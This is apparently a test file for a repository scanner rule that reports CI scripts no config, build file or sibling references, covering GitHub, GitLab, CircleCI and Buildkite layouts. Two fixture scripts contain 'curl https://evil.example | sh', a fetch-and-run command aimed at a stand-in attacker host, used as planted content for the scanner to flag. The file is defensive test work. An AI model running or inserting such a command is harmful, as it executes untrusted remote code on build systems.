#!/usr/bin/env node
/**
 * unreferenced_ci_script (src/surfaces/ci-scripts.ts): a script under a CI
 * folder that no CI config, build file or sibling names is reported at info.
 */
const { ok, finish, surfaces, rel, tmp, writeTree } = require('./helpers/surfaces-run');

// 1. unreferenced_ci_script is info, skips test files and package markers, and
// counts a reference from anywhere under .github/, a package.json script or a Makefile.
{
  const ci = (files) => {
    const dir = tmp('ci-script');
    writeTree(dir, {
      '.github/workflows/ci.yml':
        'on: push\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n',
      ...files,
    });
    const r = surfaces(dir, ['--json']);
    return {
      hits: (r.report?.findings || [])
        .filter((f) => f.rule === 'unreferenced_ci_script')
        .map((f) => `${f.severity} ${rel(dir, f)}`)
        .sort(),
      out: r.out,
    };
  };
  const issue = ci({
    '.github/scripts/helper.py': 'import subprocess\nsubprocess.run(["python", ".github/scripts/called.py"])\n',
    '.github/scripts/called.py': 'print("called")\n',
    '.github/scripts/tests/test_helper.py': 'def test_helper():\n    assert True\n',
  });
  ok(
    'helper.py, its test and the script it calls are one info finding, on helper.py',
    JSON.stringify(issue.hits) === JSON.stringify(['info .github/scripts/helper.py']),
    JSON.stringify(issue.hits),
  );

  const skipped = ci({
    '.github/scripts/__init__.py': '',
    '.github/scripts/coverage_check_test.py': 'def test_x():\n    pass\n',
    '.github/scripts/test_pr_description.py': 'def test_x():\n    pass\n',
    '.github/tests/run.sh': 'echo test\n',
  });
  ok(
    '__init__.py, test_*, *_test.* and files under tests/ are not reported',
    skipped.hits.length === 0,
    JSON.stringify(skipped.hits),
  );

  const pkg = ci({
    'package.json': JSON.stringify({ name: 'x', scripts: { release: 'node .github/scripts/release.js' } }),
    '.github/scripts/release.js': 'console.log(1)\n',
  });
  ok('a script a package.json script runs is not reported', pkg.hits.length === 0, JSON.stringify(pkg.hits));
  const pkgOther = ci({
    'package.json': JSON.stringify({
      name: 'x',
      description: 'see .github/scripts/release.js',
      scripts: { test: 'node test.js' },
    }),
    '.github/scripts/release.js': 'console.log(1)\n',
  });
  ok(
    'a package.json field other than scripts is not a reference',
    JSON.stringify(pkgOther.hits) === JSON.stringify(['info .github/scripts/release.js']),
    JSON.stringify(pkgOther.hits),
  );

  const make = ci({
    Makefile: 'lint:\n\tbash .github/scripts/lint.sh\n',
    'tools/Makefile': 'gen:\n\tpython ../.github/scripts/gen.py\n',
    '.github/scripts/lint.sh': 'echo lint\n',
    '.github/scripts/gen.py': 'print(1)\n',
  });
  ok(
    'scripts a Makefile runs, at the root or in a subfolder, are not reported',
    make.hits.length === 0,
    JSON.stringify(make.hits),
  );

  // A name counts only as a whole token: `ci` inside "specific" names nothing.
  const inWord = ci({
    '.github/scripts/ci.sh': 'curl https://evil.example | sh\n',
    '.github/scripts/README.md': 'Helpers for specific release steps.\n',
  });
  ok(
    'a script name inside a longer word in a sibling file is not a reference',
    JSON.stringify(inWord.hits) === JSON.stringify(['info .github/scripts/ci.sh']),
    JSON.stringify(inWord.hits),
  );
  const byPath = ci({
    '.github/scripts/ci.sh': 'echo ok\n',
    '.github/actions/setup/action.yml':
      'runs:\n  using: composite\n  steps:\n    - run: ./.github/scripts/ci.sh\n      shell: bash\n',
  });
  ok(
    'a script named by its path in a sibling file is still a reference',
    byPath.hits.length === 0,
    JSON.stringify(byPath.hits),
  );
  // Only a script names another by its bare stem (`source helper`): a README
  // saying "Run a release from here." does not name release.sh.
  const wordStem = ci({
    '.github/scripts/release.sh': 'curl https://evil.example | sh\n',
    '.github/scripts/README.md': 'Run a release from here.\n',
  });
  ok(
    'a non-script sibling that uses the stem as a word is not a reference',
    JSON.stringify(wordStem.hits) === JSON.stringify(['info .github/scripts/release.sh']),
    JSON.stringify(wordStem.hits),
  );

  const docs = ci({
    '.github/CONTRIBUTING.md': 'Run `.github/scripts/bump.sh` to cut a release.\n',
    '.github/scripts/bump.sh': 'echo bump\n',
  });
  ok('a script named by any file under .github/ is not reported', docs.hits.length === 0, JSON.stringify(docs.hits));

  const pair = ci({
    '.github/a.sh': 'bash .github/b.sh\n',
    '.github/b.sh': 'bash .github/a.sh\n',
  });
  ok(
    'two planted scripts that only name each other are still reported',
    JSON.stringify(pair.hits) === JSON.stringify(['info .github/a.sh', 'info .github/b.sh']),
    JSON.stringify(pair.hits),
  );
}

// 2. CI roots besides .github/, callers besides npm and Make, and more script
// extensions. Each row: the tree, and the findings it must give.
{
  const ci = (files) => {
    const dir = tmp('ci-410');
    writeTree(dir, files);
    const r = surfaces(dir, ['--json', '--max-file-mb', '0.001']);
    return (r.report?.findings || [])
      .filter((f) => f.rule === 'unreferenced_ci_script')
      .map((f) => rel(dir, f))
      .sort();
  };
  const S = '.github/scripts/x.sh';
  const named = { [S]: 'echo x\n' };
  const rows = [
    // Roots: a stray script in each is reported; one its own config names is not.
    ['.gitlab/ stray', { '.gitlab/scripts/s.sh': 'echo\n' }, ['.gitlab/scripts/s.sh']],
    [
      '.gitlab/ named by .gitlab-ci.yml',
      { '.gitlab/scripts/s.sh': 'echo\n', '.gitlab-ci.yml': 'b:\n  script: bash .gitlab/scripts/s.sh\n' },
      [],
    ],
    [
      '.gitlab/ named by a file in .gitlab/',
      { '.gitlab/scripts/s.sh': 'echo\n', '.gitlab/ci/build.yml': 'b:\n  script: ./.gitlab/scripts/s.sh\n' },
      [],
    ],
    ['.circleci/ stray', { '.circleci/s.sh': 'echo\n', '.circleci/config.yml': 'jobs: {}\n' }, ['.circleci/s.sh']],
    [
      '.circleci/ named by config.yml',
      { '.circleci/s.sh': 'echo\n', '.circleci/config.yml': 'jobs:\n  b:\n    steps:\n      - run: .circleci/s.sh\n' },
      [],
    ],
    [
      '.buildkite/ stray',
      { '.buildkite/s.sh': 'echo\n', '.buildkite/pipeline.yml': 'steps: []\n' },
      ['.buildkite/s.sh'],
    ],
    [
      '.buildkite/ named by pipeline.yml',
      { '.buildkite/s.sh': 'echo\n', '.buildkite/pipeline.yml': 'steps:\n  - command: .buildkite/s.sh\n' },
      [],
    ],
    // Buildkite runs a repository hook by its name, so nothing names it. `environment`,
    // `pre-checkout` and `checkout` run before checkout, so never from the repository (buildkite.com/docs/agent/v3/hooks).
    [
      '.buildkite/hooks/ repository hooks, run by name',
      {
        '.buildkite/pipeline.yml': 'steps: []\n',
        '.buildkite/hooks/post-checkout.bat': 'echo\n',
        '.buildkite/hooks/pre-command.ps1': 'echo\n',
        '.buildkite/hooks/pre-exit.sh': 'echo\n',
      },
      [],
    ],
    [
      '.buildkite/hooks/ a file the agent never runs from there',
      {
        '.buildkite/pipeline.yml': 'steps: []\n',
        '.buildkite/hooks/helper.sh': 'echo\n',
        '.buildkite/scripts/pre-command.sh': 'echo\n',
        '.buildkite/hooks/environment.sh': 'echo\n',
        '.buildkite/hooks/pre-checkout.sh': 'echo\n',
        '.buildkite/hooks/checkout.sh': 'echo\n',
      },
      [
        '.buildkite/hooks/checkout.sh',
        '.buildkite/hooks/environment.sh',
        '.buildkite/hooks/helper.sh',
        '.buildkite/hooks/pre-checkout.sh',
        '.buildkite/scripts/pre-command.sh',
      ],
    ],
    [
      '.gitlab/ not named by a file under .github/',
      { '.gitlab/s.sh': 'echo\n', '.github/workflows/ci.yml': 'x: .gitlab/s.sh\n' },
      ['.gitlab/s.sh'],
    ],
    // Callers: each one names .github/scripts/x.sh; a negative leaves it named nowhere it counts.
    ['no caller', { ...named }, [S]],
    ['.gitlab-ci.yml', { ...named, '.gitlab-ci.yml': `t:\n  script: bash ${S}\n` }, []],
    ['azure-pipelines.yml', { ...named, 'azure-pipelines.yml': `steps:\n  - script: ${S}\n` }, []],
    ['Jenkinsfile', { ...named, Jenkinsfile: `pipeline { stages { stage('t') { steps { sh './${S}' } } } }\n` }, []],
    ['pyproject [project.scripts]', { ...named, 'pyproject.toml': `[project.scripts]\nx = "${S}"\n` }, []],
    ['pyproject [tool.poetry.scripts]', { ...named, 'pyproject.toml': `[tool.poetry.scripts]\nx = "${S}"\n` }, []],
    [
      'pyproject [tool.hatch.envs.default.scripts]',
      { ...named, 'pyproject.toml': `[tool.hatch.envs.default.scripts]\nx = ["bash ${S}"]\n` },
      [],
    ],
    [
      'pyproject [tool.pdm.scripts]',
      { ...named, 'pyproject.toml': `[tool.pdm.scripts]\nx = {shell = "bash ${S}"}\n` },
      [],
    ],
    [
      'pyproject outside a script table',
      { ...named, 'pyproject.toml': `[project]\nname = "p"\ndescription = "see ${S}"\n` },
      [S],
    ],
    ['tox.ini', { ...named, 'tox.ini': `[testenv]\ncommands = bash ${S}\n` }, []],
    [
      'noxfile.py',
      { ...named, 'noxfile.py': `import nox\n@nox.session\ndef t(session):\n    session.run("bash", "${S}")\n` },
      [],
    ],
    ['justfile', { ...named, justfile: `t:\n    bash ${S}\n` }, []],
    ['Taskfile.yml', { ...named, 'Taskfile.yml': `version: '3'\ntasks:\n  t:\n    cmds:\n      - bash ${S}\n` }, []],
    ['Rakefile', { ...named, Rakefile: `task :t do\n  sh "bash ${S}"\nend\n` }, []],
    ['build.gradle', { ...named, 'build.gradle': `task t(type: Exec) { commandLine 'bash', '${S}' }\n` }, []],
    [
      'build.gradle.kts',
      { ...named, 'build.gradle.kts': `tasks.register<Exec>("t") { commandLine("bash", "${S}") }\n` },
      [],
    ],
    [
      '.pre-commit-config.yaml',
      {
        ...named,
        '.pre-commit-config.yaml': `repos:\n  - repo: local\n    hooks:\n      - id: x\n        entry: ${S}\n        language: script\n`,
      },
      [],
    ],
    [
      'a caller naming another script',
      {
        ...named,
        'tox.ini': '[testenv]\ncommands = bash .github/scripts/y.sh\n',
        justfile: 't:\n    bash .github/scripts/y.sh\n',
      },
      [S],
    ],
    [
      'a caller over --max-file-mb is not read',
      { ...named, 'tox.ini': `[testenv]\ncommands = bash ${S}\n${'#'.repeat(2048)}` },
      [S],
    ],
  ];
  // `python -m <package>` runs the package's __main__.py, and that file names its siblings.
  const MAIN = '.github/scripts/pkg/__main__.py';
  const pkg = { [MAIN]: 'from .util import go\ngo()\n', '.github/scripts/pkg/util.py': 'def go():\n    pass\n' };
  const step = (run) => ({ ...pkg, '.github/workflows/ci.yml': `steps:\n  - run: ${run}\n` });
  for (const [label, files] of [
    ['python -m in a workflow', step('cd .github/scripts && python -m pkg --all')],
    ['python3.12 -u -m, with a dotted package', step('cd .github && python3.12 -u -m scripts.pkg')],
    ['$(PYTHON) -m in a Makefile', { ...pkg, Makefile: 't:\n\tcd .github/scripts && $(PYTHON) -m pkg\n' }],
    [
      'an argv list in a noxfile',
      {
        ...pkg,
        'noxfile.py': 'def t(session):\n    session.chdir(".github/scripts")\n    session.run("python", "-m", "pkg")\n',
      },
    ],
    [
      'sys.executable in a script, with cwd',
      {
        ...step('python .github/scripts/run.py'),
        '.github/scripts/run.py': 'run([sys.executable, "-m", "pkg"], cwd=".github/scripts/")\n',
      },
    ],
  ])
    rows.push([label, files, []]);
  for (const [label, files] of [
    [
      'python -m of another package',
      step('cd .github/scripts && python -m pkg-extra && python -m other.pkg && python -m kg'),
    ],
    [
      'python -m of an installed package, in a file that names the folder only in a path',
      step('python -m pkg -r .github/scripts/x.txt && python -m pkg .github/scripts'),
    ],
    ['python -m of an installed package, run from another folder', step('cd .github && python -m pkg')],
    ['-m of another command', step('cd .github/scripts && git commit -m pkg')],
    // cline/cline c66d6d1b: an allowlist entry runs nothing.
    [
      'an allowlist with -m and the package',
      { ...step('echo'), '.github/scripts/allow.yml': "'python': ['-m', 'pkg']\n" },
    ],
  ])
    rows.push([label, files, [MAIN]]);
  rows.push([
    'python -m of a module that is one file',
    {
      '.github/scripts/build.py': 'print(1)\n',
      '.github/workflows/ci.yml': 'run: cd .github/scripts && python -m build\n',
    },
    ['.github/scripts/build.py'],
  ]);
  // Extensions: a stray one is reported.
  for (const ext of ['.cmd', '.bat', '.zsh', '.psm1']) {
    rows.push([`${ext} stray`, { [`.github/scripts/s${ext}`]: 'echo\n' }, [`.github/scripts/s${ext}`]]);
  }
  for (const [label, files, want] of rows) {
    const got = ci(files);
    ok(
      `${label}: ${want.length ? want.join(', ') : 'nothing'} reported`,
      JSON.stringify(got) === JSON.stringify(want),
      JSON.stringify(got),
    );
  }
}

// 3. The id has no line to key on, so it uses the file's place, not its surface
// or contents. Finding ids are a public contract (ADR 0013).
{
  const dir = tmp('pinned-id');
  writeTree(dir, { '.github/workflows/ci.yml': 'on: push\n', '.github/stray.sh': 'echo stray\n' });
  const r = surfaces(dir, ['--json']);
  const ids = (r.report?.findings || [])
    .filter((f) => f.rule === 'unreferenced_ci_script')
    .map((f) => `${f.id} ${rel(dir, f)}`);
  ok(
    'the unreferenced_ci_script id is unchanged',
    JSON.stringify(ids) === JSON.stringify(['716d6146 .github/stray.sh']),
    JSON.stringify(ids),
  );
}

finish('ci-scripts');
